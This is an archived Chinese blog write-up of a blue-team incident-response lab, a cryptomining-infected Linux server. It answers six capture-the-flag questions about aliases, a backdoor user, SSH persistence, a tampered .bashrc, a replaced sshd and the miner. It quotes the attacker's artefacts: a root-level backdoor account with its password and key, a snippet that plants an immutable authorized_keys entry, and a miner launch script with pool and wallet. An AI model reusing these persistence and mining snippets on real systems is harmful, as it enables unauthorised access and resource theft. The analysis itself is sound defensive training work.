---
title: 应急响应-服务器存在挖矿病毒
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2025/04/22/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%AD%98%E5%9C%A8%E6%8C%96%E7%9F%BF%E7%97%85%E6%AF%92
published_at: '2025-04-22'
archived_at: '2027-01-01'
category: 07-blueteam-defense
tags: []
summary: 简介1234567账户：root 密码：p@ssw0rd1231.找出被黑客修改的系统别名，并将倒数第二个别名作为Flag值提交；2.找出系统中被植入的后门用户删除掉，并将后门用户的账号作为Flag值；3.找出黑客在admin用户家目录中添加的ssh后门，将后门的写入时间作为Flag值（提交的时间格式为：2022-01...
license: 版权归原作者所有
content_hash: sha256:a96cd4be419a611080de4ca623cac461ef12f5ecb89d34aeac9981ad73a1f810
---

> **原文标题**：应急响应-服务器存在挖矿病毒
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2025/04/22/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-%E6%9C%8D%E5%8A%A1%E5%99%A8%E5%AD%98%E5%9C%A8%E6%8C%96%E7%9F%BF%E7%97%85%E6%AF%92>
> **发布日期**：2025-04-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 简介

```
账户：root 密码：p@ssw0rd123
1.找出被黑客修改的系统别名，并将倒数第二个别名作为Flag值提交；
2.找出系统中被植入的后门用户删除掉，并将后门用户的账号作为Flag值；
3.找出黑客在admin用户家目录中添加的ssh后门，将后门的写入时间作为Flag值（提交的时间格式为：2022-01-12 08:08:18）；
4.找出黑客篡改过的环境变量文件，将文件的md5值作为Flag值提交；
5.找出黑客修改了bin目录下的某个文件，将该文件的格式作为Flag值提交；
6.找出黑客植入系统中的挖矿病毒，将矿池的钱包地址作为Flag值（提交格式为：0xa1d1fadd4fa30987b7fe4f8721b022f4b4ffc9f8）提交。
```

### 1.找出被黑客修改的系统别名，并将倒数第二个别名作为Flag值提交；

> `alias`查看系统别名

`alias`
`alias |grep "printf"`

![image-20250422222949815](./images/01.webp)

![image-20250422223103938](./images/02.webp)

```
ss
```

### 2.找出系统中被植入的后门用户删除掉，并将后门用户的账号作为Flag值

`cat /etc/passwd`
`ls -al /home`

![image-20250422223331049](./images/03.webp)

```
sclipicibosu:x:0:0::/home/sclipicibosu:/bin/bash
sclipicibosu存在高权限 很可疑
```

![image-20250422223817425](./images/04.webp)

```
###Date###
user="sclipicibosu"
pass="saieilamuie"
gilimea='"'
sshkey="ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEAplmD9EFVf28OUB8tK/qJYG4ggMAw9PJzJU1AONgB5FV9w1hxxmP/+vVUfj7HgaTPB94IW4svaMe3vMTkmYm/0y9Zrh8Q2r6f/r1OqpwQU3ThLR6quOAtl7TW7y4VIQ/wxXOffINAIrEv7mi8D0XgpkiFwIUoblZY0ErPjBwy0WFqua2Z0qxx1bHoznDxPOsHMRxSge4DYA0gADttEWz8x1NZFcjMql8OOQ5IpZRsHxlO4cBVG37WyYpL7NYGF0gqnRRFSXBGduQph1dsEf3KFo83/QaSg+mm+EQiFrbVeqpm9tDjiFazbrwsw0YhT47yzKPi+Tews16sIHAvs5KZkw== sclipicibosu"
##########
确信sclipicibosu为后门用户
```

### 3.找出黑客在admin用户家目录中添加的ssh后门，将后门的写入时间作为Flag值（提交的时间格式为：2022-01-12 08:08:18）

`cat /home/admin/placi|grep "ssh"`

![image-20250422224705330](./images/05.webp)

```
chattr -i /root/.ssh ; chattr -i /root/.ssh/authorized_keys
echo $sshkey > "/root/.ssh/authorized_keys"
chmod 600 /root/.ssh/authorized_keys
chattr +i /root/.ssh/authorized_keys
定位到/root/.ssh/authorized_keys
```

> `stat`显示文件详细信息

![image-20250422225011444](./images/06.webp)

```
  File: ‘/root/.ssh/authorized_keys’
  Size: 380             Blocks: 8          IO Block: 4096   regular file
Device: fd00h/64768d    Inode: 1831437     Links: 1
Access: (0600/-rw-------)  Uid: (    0/    root)   Gid: (    0/    root)
Context: unconfined_u:object_r:ssh_home_t:s0
Access: 2022-09-14 23:24:02.610951967 +0800
Modify: 2022-09-14 23:24:27.542950770 +0800
Change: 2022-09-14 23:24:36.376950345 +0800
2022-09-14 23:24:36
```

### 4.找出黑客篡改过的环境变量文件，将文件的md5值作为Flag值提交；

`md5sum /home/admin/.bashrc`

![image-20250422234240846](./images/07.webp)

### 5.找出黑客修改了bin目录下的某个文件，将该文件的格式作为Flag值提交；

> `file`查看文件类型

`cat /home/admin/placi |grep "bin"`

![image-20250423001533048](./images/08.webp)

```
-bash-4.2# file /usr/bin/sshd
/usr/bin/sshd: ASCII text
ASCII text
```

### 6.找出黑客植入系统中的挖矿病毒，将矿池的钱包地址作为Flag值（提交格式为：0xa1d1fadd4fa30987b7fe4f8721b022f4b4ffc9f8）提交。

![image-20250423001757302](./images/09.webp)

```bash
#!/bin/bash
m1lbe1()
{
if ! pgrep -x ethminer >/dev/null
then
                cd /home/admin/bin
        ./ethminer -P stratum1+tcp://0xd281ffdd4fb30987b7fe4f8721b022f4b4ffc9f8.ethminer:sclipicinr1@gmail.com@eth-asia1.nanopool.org:9999 --report-hashrate >/dev/null 2>&1 & disown $*
else
        exit;
fi
}
m1lbe1
# 0xd281ffdd4fb30987b7fe4f8721b022f4b4ffc9f8
```
